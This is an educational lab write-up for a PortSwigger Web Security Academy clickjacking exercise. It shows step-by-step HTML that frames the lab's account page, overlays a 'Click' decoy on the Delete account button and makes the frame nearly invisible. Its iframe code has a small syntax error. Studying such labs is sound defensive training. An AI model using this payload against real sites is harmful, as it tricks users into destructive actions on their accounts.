---
title: "Basic Clickjacking with CSRF Protection | PortSwigger"
description: >-
  Basic Clickjacking with CSRF Protection notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-pointer
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Basic Clickjacking with CSRF Protection

### Basic Clickjacking with CSRF Token Protection

{% embed URL="https://portswigger.net/web-security/clickjacking/lab-basic-CSRF-protected" %}

This lab contains a connection feature as well as a  Delete account  button protected by a **CRF token**. /
The aim is to encourage the user to click on an item displaying the word "Click" on a lure site, so as to delete his account.

**Provided credentials:**

* wiener : peter

On the account page, we find the function **Delete account**.

<figure><img src="../../.gitbook/assets/image (359).png" alt=""><figcaption></figcaption></figure>

The idea is to use a **`<iframe>`** tag to embed this page into our own site and deceive the user by clicking it in the right place.

```html
<style>
iframe{
width: 500px;
height: 600px;
}
</style>
<iframe src ="https://0aff004103a38073e5623c7500bd0041.web-security-academy.net/my-account"</iframe>
```

This step allows us to display the target page in our own site.

<figure><img src="../../.gitbook/assets/image (360).png" alt=""><figcaption></figcaption></figure>

Place misleading text ("Click") exactly above the _Delete account_ button:

```html
<style>
iframe{
width: 500px;
height: 600px;
}
div{
position: relative;
top: 505px;
left: 70px;
}

</style>
<div>Click</div>
<iframe src ="https://0aff004103a38073e5623c7500bd0041.web-security-academy.net/my-account"</iframe>
```

<figure><img src="../../.gitbook/assets/image (361).png" alt=""><figcaption></figcaption></figure>

For the victim not to see the actual interface, the **transparency** of the frame is reduced:

```html
<style>
iframe{
width: 500px;
height: 600px;
opacity: 0.01;
}
div{
position: relative;
top: 505px;
left: 70px;
}

</style>
<div>Click</div>
<iframe src ="https://0aff004103a38073e5623c7500bd0041.web-security-academy.net/my-account"</iframe>
```

If the bottom of the page does not appear, it is probably due to the absence of the `frameborder="0"` parameter or to a site security policy. /
The appearance can be adjusted as follows:

<figure><img src="../../.gitbook/assets/image (362).png" alt=""><figcaption></figcaption></figure>
